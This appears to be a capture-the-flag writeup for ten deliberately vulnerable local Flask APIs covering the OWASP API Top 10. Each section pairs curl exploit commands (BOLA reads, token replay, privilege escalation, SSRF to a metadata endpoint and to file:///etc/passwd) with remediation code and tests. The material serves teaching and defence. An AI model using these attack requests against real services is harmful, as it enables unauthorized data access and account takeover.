# terminators-ctf — OWASP API Top 10 2023 Solve Writeups

Step-by-step guides for exploiting and remediating each of the 10 deliberately
vulnerable Flask + SQLite APIs.

Every API uses bearer-token auth:
- `POST /register`  → `{"username","password"}`
- `POST /login`     → `{"access_token": "<TOKEN>"}`
- Protected calls: `curl -H "Authorization: Bearer <TOKEN>" ...`

Base URL per challenge: `http://localhost:5001` … `5010`.

## Table of contents

1. [API1 — Broken Object Level Authorization](#api1-bola)
2. [API2 — Broken Authentication](#api2-broken-auth)
3. [API3 — Broken Object Property Level Authorization](#api3-bopla)
4. [API4 — Unrestricted Resource Consumption](#api4-resource-consumption)
5. [API5 — Broken Function Level Authorization](#api5-bfla)
6. [API6 — Unrestricted Access to Sensitive Business Flows](#api6-business-flow)
7. [API7 — Server-Side Request Forgery](#api7-ssrf)
8. [API8 — Security Misconfiguration](#api8-misconfiguration)
9. [API9 — Improper Inventory Management](#api9-inventory)
10. [API10 — Unsafe Consumption of APIs](#api10-unsafe-api-consumption)

---

## API1 — Broken Object Level Authorization (BOLA)

**Port:** 5001  
**Flag:** stored in `invoices.note` of an invoice owned by a *different* tenant (Bob's invoice, `FLAG{bola_...}`).

### The flaw
`GET /invoices/<id>`, `PATCH /invoices/<id>`, `GET /invoices/<id>/line-items`, `GET /batch?ids=...`, and `GET /exports/<id>` never verify that the requesting user owns the object (no `tenant_id` / `user_id` check). Any bearer token can read or modify any invoice or export job.

### How to exploit (obtain the flag)
```bash
# 1. Register + log in as alice
curl -s -X POST http://localhost:5001/register -H 'Content-Type: application/json' \
  -d '{"username":"alice","password":"password"}'
curl -s -X POST http://localhost:5001/login -H 'Content-Type: application/json' \
  -d '{"username":"alice","password":"password"}'
# => {"access_token":"<TOKEN_A>","token_type":"Bearer",...}

# 2. Bob's invoice ID is discoverable via /batch (no ownership filter)
TOKEN_A="<TOKEN_A>"
curl -s "http://localhost:5001/batch?ids=dummy" -H "Authorization: Bearer $TOKEN_A"
# In the seeded data Bob's invoice id is fixed; in practice enumerate via /batch
# or by guessing UUIDs is infeasible, so use /batch with a known id or seed knowledge.
# With seed knowledge of Bob's invoice id (<INV_B>):
curl -s "http://localhost:5001/invoices/<INV_B>" -H "Authorization: Bearer $TOKEN_A"
# => {"note":"FLAG{bola_...}","user_id":<bob>,"tenant_id":<tenant_b>,...}
```

### How to fix
Add a centralized ownership helper and call it in *every* object route before returning/mutating:

```python
def require_ownership(row):
    if row is None:
        abort(404)
    if row["tenant_id"] != g.current_user["tenant_id"] or row["user_id"] != g.current_user["id"]:
        abort(403)
    return row

@app.get("/invoices/<invoice_id>")
def get_invoice(invoice_id):
    row = require_ownership(qone("SELECT * FROM invoices WHERE id = ?", (invoice_id,)))
    return jsonify(dict(row))
```

For `/batch`, filter results to rows the current user owns:
```python
rows = [dict(r) for r in rows if r["tenant_id"] == g.current_user["tenant_id"] and r["user_id"] == g.current_user["id"]]
```

### Verify
Run `pytest` — `test_cannot_see_other_user_invoice`, `test_batch_exposes_other_user_invoices`, `test_cannot_patch_other_user_invoice`, and `test_flag_not_deletable` should pass.

---

## API2 — Broken Authentication

**Port:** 5002  
**Flag:** stored in `profiles.secret_note` for user `bob` (`FLAG{broken_auth_...}`), reachable through `/profile` with a revoked/stale token.

### The flaw
- `POST /refresh` does not rotate/revoke the refresh token → reuse & concurrent refresh both succeed.
- `POST /logout` revokes only the presented access token → all other tokens stay valid.
- `GET /profile` validates token *expiration* but not *revocation* (inconsistent with `/me`) → a revoked token still returns bob's profile/FLAG.
- `POST /verify-step-up` never marks the code used → replayable.

### How to exploit
```bash
TOKEN="<ALICE_ACCESS_TOKEN>"
REFRESH="<ALICE_REFRESH_TOKEN>"

# 1. Refresh-token reuse (no rotation)
curl -s -X POST http://localhost:5002/refresh -H 'Content-Type: application/json' \
  -d "{\"refresh_token\":\"$REFRESH\"}"
curl -s -X POST http://localhost:5002/refresh -H 'Content-Type: application/json' \
  -d "{\"refresh_token\":\"$REFRESH\"}"   # vulnerable: 200 again

# 2. Logout does not invalidate all tokens
curl -s -X POST http://localhost:5002/logout -H "Authorization: Bearer $TOKEN"
# Bob's FLAG is still reachable via /profile with the revoked token:
curl -s "http://localhost:5002/profile" -H "Authorization: Bearer $TOKEN"
# => {"secret_note":"FLAG{broken_auth_...}"}

# 3. Step-up code replay
curl -s -X POST http://localhost:5002/step-up -H "Authorization: Bearer $TOKEN"
# => {"code":"123456"}
curl -s -X POST http://localhost:5002/verify-step-up -H "Authorization: Bearer $TOKEN" \
  -d '{"code":"123456"}'   # 200
curl -s -X POST http://localhost:5002/verify-step-up -H "Authorization: Bearer $TOKEN" \
  -d '{"code":"123456"}'   # vulnerable: 200 again (should be 401)
```

### How to fix
- On refresh: revoke the presented refresh token, issue a new one, store `rotated_from`, and reject reuse.
- On logout: revoke **all** `access_tokens` and `refresh_tokens` for the user and revoke their sessions.
- Apply identical revocation + expiration checks on **every** bearer endpoint (make `/profile` use the same strict check as `/me`).
- Mark step-up codes `used = 1` on verification and bind them to the issuing session.

### Verify
`pytest` — `test_refresh_rotation_revokes_old_token`, `test_concurrent_refresh_only_one_succeeds`, `test_logout_invalidates_all_user_tokens`, `test_revoked_token_rejected_consistently`, `test_step_up_code_single_use`, and `test_bob_profile_contains_flag` should pass.

---

## API3 — Broken Object Property Level Authorization (BOPLA)

**Port:** 5003  
**Flag:** stored in `Project Alpha.note` (`FLAG{bopla_...}`), plus sensitive columns `plan_tier` and `internal_flag`.

### The flaw
- `GET /projects/<id>` serializes **all** columns to every role → members see `plan_tier`, `internal_flag`, and `note` (FLAG).
- `GET /projects` aggregate endpoint returns all fields to every role.
- `PATCH /projects/<id>` accepts any writable column → a member can flip `plan_tier`, `internal_flag`, `approval_state`.

### How to exploit
```bash
TOKEN_M="<MEMBER_TOKEN>"   # member_user
TOKEN_A="<ADMIN_TOKEN>"    # admin_user

# 1. Member reads sensitive fields (FLAG leak)
curl -s "http://localhost:5003/projects/<PROJECT_ALPHA_ID>" -H "Authorization: Bearer $TOKEN_M"
# => {"note":"FLAG{bopla_...}","internal_flag":1,"plan_tier":"enterprise",...}

# 2. Aggregate list leaks fields to members
curl -s "http://localhost:5003/projects" -H "Authorization: Bearer $TOKEN_M"

# 3. Member updates workflow-controlled field
curl -s -X PATCH http://localhost:5003/projects/<PROJECT_ALPHA_ID> \
  -H "Authorization: Bearer $TOKEN_M" -H 'Content-Type: application/json' \
  -d '{"plan_tier":"enterprise","internal_flag":1,"approval_state":"approved"}'
# vulnerable: 200 and fields are persisted
```

### How to fix
Define per-role read/write allowlists and enforce them:

```python
PROJECT_READ_FIELDS = {
    "member": {"id","name","approval_state","owner_id","created_at"},
    "admin":  {"id","name","plan_tier","approval_state","internal_flag","owner_id","created_at","note"},
}
PROJECT_WRITE_FIELDS = {
    "member": {"name"},
    "admin":  {"name","plan_tier","approval_state"},
}

def serialize(row, role):
    allowed = PROJECT_READ_FIELDS.get(role, PROJECT_READ_FIELDS["member"])
    return {k: row[k] for k in row.keys() if k in allowed}

@app.patch("/projects/<project_id>")
def update_project(project_id):
    ...
    allowed = PROJECT_WRITE_FIELDS.get(g.current_user["role"], PROJECT_WRITE_FIELDS["member"])
    for key, value in data.items():
        if key not in allowed:
            abort(403)   # or ignore
        ...
```

### Verify
`pytest` — `test_member_read_hides_sensitive_fields`, `test_member_cannot_see_flag`, `test_aggregate_list_applies_read_allowlist`, and `test_member_cannot_write_sensitive_fields` should pass.

---

## API4 — Unrestricted Resource Consumption

**Port:** 5004  
**Flag:** hidden in `events.note` for one row (`FLAG{resource_consumption_...}`).

### The flaw
- `POST /reports` accepts an unbounded `limit` and interpolates `group_by` → huge GROUP BY result sets can surface the FLAG.
- `POST /uploads` has no payload-size or row-count cap.
- `POST /jobs` accepts unbounded `batch_size` with no throttling.

### How to exploit
```bash
TOKEN="<REPORTER_TOKEN>"

# 1. Unbounded report limit surfaces FLAG
curl -s -X POST http://localhost:5004/reports -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"group_by":"category","limit":1000000}'
# Search response for "FLAG{"

# 2. Oversized upload accepted
BIG="$(python3 -c "print('x,'*5000000)")"
curl -s -X POST http://localhost:5004/uploads -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d "{\"content\":\"$BIG\",\"filename\":\"big.csv\"}"
# => 201 (should be 413)

# 3. Unbounded batch job
curl -s -X POST http://localhost:5004/jobs -H "Authorization: Bearer $TOKEN" \
  -d '{"batch_size":1000000}'   # => 201 (should be 400)
```

### How to fix
- Enforce `MAX_PAYLOAD_BYTES` in `before_request` (return 413).
- Whitelist `group_by` columns; never interpolate user input into SQL; cap `LIMIT` (e.g. `MAX_REPORT_LIMIT = 1000`).
- Cap upload row count and JSON array size; cap job `batch_size`; add rate limiting/backpressure (e.g. Flask-Limiter).

### Verify
`pytest` — `test_report_limit_capped`, `test_upload_row_limit`, `test_upload_payload_size_limit`, `test_job_batch_size_capped`, and `test_report_exposes_flag` should pass.

---

## API5 — Broken Function Level Authorization (BFLA)

**Port:** 5005  
**Flag:** stored as a resource name and returned by `/internal/diagnostic` (`FLAG{bfla_...}`).

### The flaw
`/admin/*` and `/internal/*` routes have no role guards → any authenticated user (including a plain `member`) can list users, create admin users, change tenant settings, and read internal diagnostic data (FLAG).

### How to exploit
```bash
TOKEN_M="<MEMBER_TOKEN>"
TOKEN_TA="<TENANT_ADMIN_TOKEN>"
TOKEN_S="<SUPPORT_TOKEN>"

# 1. Member reaches admin route (should be 403)
curl -s "http://localhost:5005/admin/users" -H "Authorization: Bearer $TOKEN_M"
# => 200 with user list

# 2. Member creates an admin user
curl -s -X POST http://localhost:5005/admin/users -H "Authorization: Bearer $TOKEN_M" \
  -d '{"username":"evil","password":"pw","role":"tenant_admin"}'

# 3. Member reads internal diagnostic (FLAG)
curl -s "http://localhost:5005/internal/diagnostic" -H "Authorization: Bearer $TOKEN_M"
# => {"diagnostic":"FLAG{bfla_...}"}
```

### How to fix
Add `require_role(*roles)` and apply it on every admin/internal route (default-deny). Tenant-admin routes must also verify the user belongs to the tenant being touched; internal routes restricted to `support`.

```python
def require_role(*roles):
    if g.current_user["role"] not in roles:
        abort(403)

@admin_bp.get("/users")
def admin_list_users():
    require_role("tenant_admin","support")
    ...

@internal_bp.get("/diagnostic")
def internal_diagnostic():
    require_role("support")
    ...
```

### Verify
`pytest` — `test_member_cannot_list_admin_users`, `test_member_cannot_create_admin_user`, `test_member_cannot_update_tenant_settings`, `test_member_cannot_access_internal_diagnostic`, `test_member_cannot_access_internal_routes` should pass; `test_support_can_access_internal_diagnostic` and `test_tenant_admin_can_access_admin_routes` should still pass.

---

## API6 — Unrestricted Access to Sensitive Business Flows

**Port:** 5006  
**Flag:** stored in seat `S01.note` (`FLAG{business_flow_...}`).

### The flaw
- `POST /holds` has no availability check, no `held_until` TTL, no per-user hold limit → ties up inventory.
- `POST /confirm` confirms without a valid prior active hold (step-order bypass).
- `POST /release` releases without requiring a prior hold/confirmation.
- `POST /promo` has no `max_uses`/`used_count` enforcement → reusable past limit.

### How to exploit
```bash
TOKEN_A="<BUYER_A_TOKEN>"
TOKEN_B="<BUYER_B_TOKEN>"
EVENT_ID="<EVENT_ID>"
SEAT_ID="<S01_ID>"

# 1. Double-hold same seat (inventory abuse)
curl -s -X POST http://localhost:5006/holds -H "Authorization: Bearer $TOKEN_A" \
  -d "{\"event_id\":\"$EVENT_ID\",\"seat_id\":\"$SEAT_ID\"}"   # 201
curl -s -X POST http://localhost:5006/holds -H "Authorization: Bearer $TOKEN_B" \
  -d "{\"event_id\":\"$EVENT_ID\",\"seat_id\":\"$SEAT_ID\"}"   # vulnerable: 201 (should be 409)

# 2. Confirm without active hold (step-order bypass)
curl -s -X POST http://localhost:5006/confirm -H "Authorization: Bearer $TOKEN_A" \
  -d "{\"event_id\":\"$EVENT_ID\",\"seat_id\":\"$SEAT_ID\"}"   # vulnerable: 200

# 3. Release without prior hold
curl -s -X POST http://localhost:5006/release -H "Authorization: Bearer $TOKEN_A" \
  -d "{\"event_id\":\"$EVENT_ID\",\"seat_id\":\"$SEAT_ID\"}"   # vulnerable: 200

# 4. Promo reused past max_uses
CODE="SAVE20"
for i in 1 2 3 4; do
  curl -s -X POST http://localhost:5006/promo -H "Authorization: Bearer $TOKEN_A" \
    -d "{\"event_id\":\"$EVENT_ID\",\"code\":\"$CODE\"}"
done   # vulnerable: all four return 200 (should reject 4th with 403)
```

### How to fix
Use a SQLite transaction: check `status='available'`, then atomically flip to `held` and set `held_until = now + TTL`. Reject `confirm` unless a non-expired active hold exists for (user, seat); transition held → confirmed. Reject `release` unless the user owns an active hold/reservation. Enforce `promo_codes.used_count < max_uses` atomically; add hold-expiration cleanup.

### Verify
`pytest` — `test_double_hold_same_seat_is_conflict`, `test_confirm_without_active_hold_is_conflict`, `test_release_without_hold_is_conflict`, and `test_promo_enforces_max_uses` should pass.

---

## API7 — Server-Side Request Forgery (SSRF)

**Port:** 5007  
**Flag:** served by a simulated internal metadata endpoint (`/_sim/metadata` returns `FLAG{ssrf_...}`).

### The flaw
`POST /manifests` fetches an arbitrary caller-supplied URL server-side with no scheme/host/IP/port validation and follows redirects → can reach loopback, link-local/metadata (169.254.169.254), private ranges, `file://`, and custom ports.

### How to exploit
```bash
TOKEN="<IMPORTER_TOKEN>"

# 1. Reach internal metadata and exfiltrate FLAG
curl -s -X POST http://localhost:5007/manifests -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"url":"http://127.0.0.1:5007/_sim/metadata"}'
# => body_preview contains "FLAG{ssrf_...}"

# 2. Unsafe scheme not blocked
curl -s -X POST http://localhost:5007/manifests -H "Authorization: Bearer $TOKEN" \
  -d '{"url":"file:///etc/passwd"}'   # vulnerable: not rejected with 400
```

### How to fix
- Validate scheme ∈ {http, https}; require a hostname; restrict ports to {80, 443}.
- Resolve the host and reject loopback, link-local, private/reserved/multicast IPv4 and IPv6 (including 169.254.169.254).
- Disable automatic redirects (or validate every redirect target); cap response size/timeout; run fetches in an isolated context.

### Verify
`pytest` — tests confirm no host/IP validation exists and an internal metadata URL can be reached. After fixing, internal/unsafe URLs return 400 before any fetch.

---

## API8 — Security Misconfiguration

**Port:** 5008  
**Flag:** returned by exposed `/debug` and `/metrics` (`FLAG{misconfiguration_...}`).

### The flaw
- CORS: `Access-Control-Allow-Origin: *` + `Access-Control-Allow-Credentials: true` on every response.
- `/debug` openly returns env vars, secret key, and FLAG.
- `/metrics` openly returns FLAG without auth.
- Session cookies lack `Secure`/`HttpOnly`; hardcoded insecure dev secret.
- Verbose error traces returned to clients on 500.

### How to exploit
```bash
# 1. Open /debug leaks FLAG + secret key
curl -s http://localhost:5008/debug
# => {"flag":"FLAG{misconfiguration_...}","secret_key":"insecure-dev-secret",...}

# 2. Open /metrics leaks FLAG
curl -s http://localhost:5008/metrics
# => {"flag":"FLAG{misconfiguration_...}","requests_total":12345,...}

# 3. Wildcard CORS with credentials
curl -s -I http://localhost:5008/api/status
# => Access-Control-Allow-Origin: *  /  Access-Control-Allow-Credentials: true

# 4. Error traceback leakage
curl -s http://localhost:5008/api/trigger-error
# => 500 with full "traceback"

# 5. Insecure session cookie
curl -s -X POST http://localhost:5008/login -d '{"username":"user","password":"password"}'
# => Set-Cookie lacks Secure/HttpOnly
```

### How to fix
- Default CORS to a specific allowlist (never `*` with credentials); protect or remove `/debug` and `/metrics`.
- Set `SESSION_COOKIE_SECURE`, `SESSION_COOKIE_HTTPONLY`, `SESSION_COOKIE_SAMESITE="Lax"`/`"Strict"`; use a strong random secret.
- Return generic error messages to clients; log tracebacks server-side only.
- Add startup configuration checks that fail fast on insecure production settings.

### Verify
`pytest` — `test_cors_wildcard`, `test_debug_endpoint_public`, `test_metrics_endpoint_public`, `test_error_response_leaks_traceback`, and `test_session_cookie_insecure_flags` confirm the misconfigurations. After fixing they should pass (secure behavior).

---

## API9 — Improper Inventory Management

**Port:** 5009  
**Flag:** stored in a `ledger_entries.note` (`api_version='v2'`) (`FLAG{legacy_endpoint_...}`).

### The flaw
Undocumented `/legacy/pay` runs alongside v1/v2/beta with **no authentication** and **no amount validation** (accepts negatives). No route catalog, no deprecation headers, no sunset plan.

### How to exploit
```bash
# 1. Legacy endpoint accepts unauthenticated negative payment
curl -s -X POST http://localhost:5009/legacy/pay \
  -d '{"amount":-100,"txn_id":"txn-legacy-abuse","note":"FLAG{...}"}'
# => 201 (should be 401)

# 2. Route catalog lists legacy path
curl -s http://localhost:5009/__routes__
# => includes "/legacy/pay" alongside "/v2/payments"
```

### How to fix
- Add `GET /__routes__` to catalog active routes/versions.
- Retire `/legacy/pay` or harden it to match v2 (auth + amount validation) with `Deprecation`/`Link` sunset headers.
- Enforce auth + validation uniformly across all versions; version the data (`api_version`) and document deprecation/sunset dates.

### Verify
`pytest` — `test_legacy_endpoint_requires_auth_after_fix`, `test_legacy_endpoint_validates_amount_after_fix`, `test_v2_requires_auth`, `test_v2_rejects_negative_amount`, `test_v2_accepts_valid_payment`, and `test_route_catalog_includes_legacy` should pass.

---

## API10 — Unsafe Consumption of APIs

**Port:** 5010  
**Flag:** embedded in the simulated **payment** upstream response `note` (`FLAG{unsafe_upstream_...}`).

### The flaw
`POST /orders` consumes untrusted third-party APIs with no schema validation, no request timeouts, no signature/authenticity checks, and no fallback handling; external responses are persisted raw.

### How to exploit
```bash
TOKEN="<USER_TOKEN>"

# 1. Malformed upstream JSON persisted raw
curl -s -X POST http://localhost:5010/_sim/config -H "Authorization: Bearer $TOKEN" \
  -d '{"service":"payment","body":"{not valid json","signature":"sig-payment"}'
curl -s -X POST http://localhost:5010/orders -H "Authorization: Bearer $TOKEN" \
  -d '{"user_id":"user","total":10.00}'
# => 201 with malformed payment_response stored

# 2. Unsigned/unverified upstream response accepted
curl -s -X POST http://localhost:5010/_sim/config -H "Authorization: Bearer $TOKEN" \
  -d '{"service":"payment","body":"{\"status\":\"charged\",\"transaction_id\":\"t1\"}","signature":null}'
curl -s -X POST http://localhost:5010/orders -H "Authorization: Bearer $TOKEN" \
  -d '{"user_id":"user","total":10.00}'
# => 201 (should be 402)
```

### How to fix
- Validate every upstream response against a strict schema before persisting.
- Enforce per-request timeouts on outbound calls (threading/circuit breaker).
- Verify signatures/authenticity of upstream callbacks; reject unverified payloads (402).
- Add resilient fallbacks (degraded order status, retry with backoff, circuit breaker).

### Verify
`pytest` — `test_malformed_upstream_response_rejected` and `test_unverified_upstream_response_rejected` should pass; `test_valid_order_fulfilled` and `test_order_persists_upstream_responses` confirm legitimate flow still works.

---

## Running everything

```bash
# From the repository root
./run_tests.sh
```

Or per challenge:
```bash
cd api1_bola
pip install flask pytest
python app.py        # :5001
pytest               # confirms the flaw is present (expected failures)
```

After applying the fixes described above, re-run `pytest` — the previously-failing tests should pass, demonstrating each vulnerability is remediated. A user cannot delete any `FLAG{}` (no flag-deletion endpoint is exposed in any API).
